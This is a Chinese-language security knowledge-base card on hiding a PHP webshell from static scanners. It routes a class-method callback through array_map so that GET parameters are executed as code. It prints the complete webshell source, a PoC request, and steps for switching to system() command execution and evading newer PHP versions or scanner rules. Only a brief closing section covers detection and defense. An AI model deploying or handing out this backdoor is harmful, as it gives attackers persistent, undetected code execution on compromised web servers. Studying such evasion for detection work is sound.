---
id: web-php-rce-webshell-array-map-class-callable-evasion
title: PHP WebShell 免杀：array_map 回调改传「类名::方法名」字符串 x::f，在类方法内完成 $b($a) 变量函数调用，静态查杀零检出
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-array-map-class-callable-evasion
tags:
- php
- webshell
- av-bypass
- static-scan
- assert
- array-map
- callback
- class-method
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:52:12+08:00'
  notes: 已对照原文与全部 28 张图片核对：类内隐藏变量函数 0 检出、array_map('x::f', array($_GET[b]), array($_GET[a])) PoC、浏览器 a=phpinfo();&b=assert 在 PHP 5.4.45 执行成功（伴 Strict Standards 提示）、array_map(base64_decode) 5 级已知后门基线均一致；dedup top 候选为类封装 assert 卡（likely_duplicate/append_scenario 0.9262，其仍被报已知后门），本卡回调串与类方法隐藏 sink 机制不同，--force 理由成立。
url: /docs/web/php/rce/web-php-rce-webshell-array-map-class-callable-evasion/
draft: false
kb_aliases:
- array_map 类方法回调免杀
- array_map('x::f') 一句话
- 类名::方法名 callable 绕过
- x::f 静态调用非静态方法
- array_map 回调藏在类方法里
---

## 一句话结论

`array_map` 一句话已被静态规则库收录（如 `array_map(base64_decode($e), $arr)` 被报「已知后门」）时，可把回调从函数名字符串换成「类名::方法名」形式的 callable：`class x { function f($b,$a){ $b($a); } } $staticMethod = 'x::f'; array_map($staticMethod, array($_GET[b]), array($_GET[a]));`。array_map 会把两个数组的元素按位传给类方法 `f('assert','phpinfo();')`，方法内 `$b($a)` 等价于 `assert('phpinfo();')` 执行代码；由于危险调用不在源码顶层、而是藏在类方法内且回调参数只是不含敏感字样的字符串，静态查杀引擎不进入类内部，扫描结果为 0「正常」，浏览器请求 `?a=phpinfo();&b=assert` 正常执行（原文实测 PHP 5.4.45）。

## 原理

- **array_map 的多数组语义**：`array_map(callable $callback, array $array1, array $array2, ...)` 会按位置把各数组第 i 个元素一起传给 `$callback`；`array_map('x::f', array($_GET[b]), array($_GET[a]))` 等价于调用 `x::f($_GET[b], $_GET[a])`。原文中 GET 参数为 `b=assert`、`a=phpinfo();`，于是 `x::f('assert','phpinfo();')`。
- **「类名::方法名」是合法 callable**：PHP 文档给出的 array_map 示例即 `array_map('Demo\A::hi', [])`；把类方法名字符串作为第一参数即可让 array_map 调到类方法。`f` 未声明为 static 时被静态调用在 PHP 5.x 只抛 Strict Standards 提示、PHP 7 为 Deprecated，仍会执行（PHP 8 起直接报错）。
- **类方法内的变量函数调用**：`f($b,$a){ $b($a); }` 里 `$b='assert'`，`$a='phpinfo();'`，`$b($a)` 即 `assert('phpinfo();')`；PHP 5.x/7.0 且 `zend.assertions=1` 时 assert 字符串参数按 PHP 代码求值，phpinfo() 被执行。也可以用 `b=system&a=id` 等真实函数直接命令执行。
- **为什么能绕过**：查杀规则对 `array_map` 的典型命中形态是「回调参数直接是危险函数名/编码函数（如 `array_map(base64_decode(...), ...)`）或超全局直接进回调」；本例第一参数是普通变量 `$staticMethod`（值为无敏感词的 `'x::f'`），真正的 sink `$b($a)` 在类方法体内。原文测试的静态查杀引擎**不进入类中的函数体做检查**（原文 2.4 节实测类内 `@assert($a)` 仅 1 级、类内变量函数 0 级），也不把 `'x::f'` 字符串解析回类方法，两层叠加后整份文件扫描 0 检出。

## 触发条件

- 目标 PHP 5.x（原文实测 5.4.45）或 PHP 7.x：非静态方法被静态调用仍可执行；PHP 8 起报 `Non-static method cannot be called statically` 失效。
- 若用 assert 作 `$b`：需 PHP ≤7.0（7.1 起动态调用的字符串断言报错）且 `zend.assertions=1`；也可换 `system`/`passthru` 等未被 disable_functions 禁用的真实函数。
- 攻击者已能把 PHP 文件写入 Web 目录并可访问；能控制 GET 参数（函数名与代码/命令）。
- 静态查杀引擎以关键字/固定结构匹配为主，不分析类方法体、不解析 `类名::方法名` 形式的 callable 字符串（原文所用查杀工具版本未点名，换引擎/规则版本可能失效）。

## 利用步骤

1. 落地 webshell 文件（上传、写文件、包含等前置手段）：

   ```php
   <?php
   class x {
       function f($b, $a) {
           $b($a);
       }
   }
   $staticMethod = 'x::f';
   array_map($staticMethod, array($_GET[b]), array($_GET[a]));
   ?>
   ```

2. 访问 `http://target/1.php?a=phpinfo();&b=assert` 验证执行（页面出现 phpinfo 输出，原文截图伴随 `Use of undefined constant b/a` 提示与 Strict Standards 提示，不影响执行）。
3. 把 `b` 换成 `system`、`a` 换成 `id` 或任意单参函数与参数，即可命令执行 / 文件读取。
4. 若目标为 PHP 8 或被规则命中：把 `f` 声明为 `static function f(...)`（PHP 5/7/8 均可静态调用）；再叠加变量名/字符串混淆或改用其他回调 sink。

## PoC

```php
<?php
class x {
    function f($b, $a) {
        $b($a);
    }
}
$staticMethod = 'x::f';
array_map($staticMethod, array($_GET[b]), array($_GET[a]));
?>
```

```http
GET /1.php?a=phpinfo();&b=assert HTTP/1.1
Host: target
```

```text
预期：array_map 调 x::f('assert','phpinfo();') → assert 求值 phpinfo()，页面输出 PHP Version 信息；
静态扫描结果 0「正常」。
```

## 变体与关联

- 同族「类/方法包裹变量函数」免杀：[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]（类/魔术方法内藏变量函数，静态查杀 0 检出）；[[web-php-rce-webshell-oop-wrapper-reflection-trait-evasion]]（反射 newInstance/__invoke/trait/静态调用非静态方法包装 `$fn($arg)`）。
- `array_map` 直接回调 assert 的类封装写法：[[web-php-rce-class-array-map-assert-webshell]]（`array_map($this->a, $this->b)`，属性存 assert 与参数数组）。
- 变体：`$staticMethod` 可直接内联写成 `array_map('x::f', ...)`；类方法可换成 `public static function`；`f` 里也可换成 `call_user_func($b,$a)`、`$b[$a]` 等；回调函数可从 `$_GET` 取其他 callable（如 `base64_decode`、`system`）。
- 边界：PHP 8 静态调用非静态方法 fatal；PHP 7.1+ 动态字符串断言失效；`disable_functions` 禁用目标函数；新一代 AST 引擎可能对类内动态调用做跨方法分析。

## 检测与防御

- 静态检测：对 `array_map`/`array_filter`/`usort`/`call_user_func(_array)` 的回调参数为变量或含 `::` 的字符串时，解析并进入对应类方法体继续扫描；对类方法体内的 `$var(...)` 动态调用、`$var($var)` 形态建规则，而不是只扫顶层语句。
- 防御：`zend.assertions=-1` 并升级 PHP 8+（消除字符串 assert 与静态调用非静态方法）；`disable_functions` 禁用 system/exec/passthru 等；上传目录禁止 PHP 解析、Web 目录只读；部署 RASP 监控动态函数调用与子进程。
